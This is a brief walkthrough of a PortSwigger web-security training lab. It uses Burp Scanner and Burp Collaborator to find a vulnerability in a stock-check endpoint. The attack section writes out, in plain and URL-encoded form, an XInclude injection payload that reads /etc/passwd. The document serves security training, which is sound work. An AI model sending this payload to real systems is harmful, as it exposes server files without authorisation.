## Lab: Discovering vulnerabilities quickly with targeted scanning
[This lab](https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-discovering-vulnerabilities-quickly-with-targeted-scanning) looks to find vulnerabilities quick using **Burp active scan**. [Help here.](https://www.youtube.com/watch?v=ITD-ZynrFuQ)

### Reconnaissance
1. Send `POST /product/stock` to **Active scan**
![alt text](image.png)

or:
![alt text](image-4.png)

2. **Dashboard**. Check results. Observe that vulnerability is found.
![alt text](image-1.png)
3. Go to **Burp Collaborator** and click **Copy to clipboard**
4. Send `POST /product/stock` to **Burp Repeater** and use suggested payload with collaborator server
![alt text](image-2.png)
5. Verify in **Burp Collaborator** by clicking **poll now** to see request is sent to collaborator server. 

This evaluation confirms there is a vulnerability.

### Attack
Notice that collaborator server is not used.
1. Craft parameter
```html
productId=<svo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></svo>&storeId=1
```
2. Do URL-Encoding for `productId` parameter
```html
productId=<svo+xmlns%3axi%3d"http%3a//www.w3.org/2001/XInclude"><xi%3ainclude+parse%3d"text"+href%3d"file%3a///etc/passwd"/></svo>&storeId=1 
```
3. Send request
![alt text](image-3.png)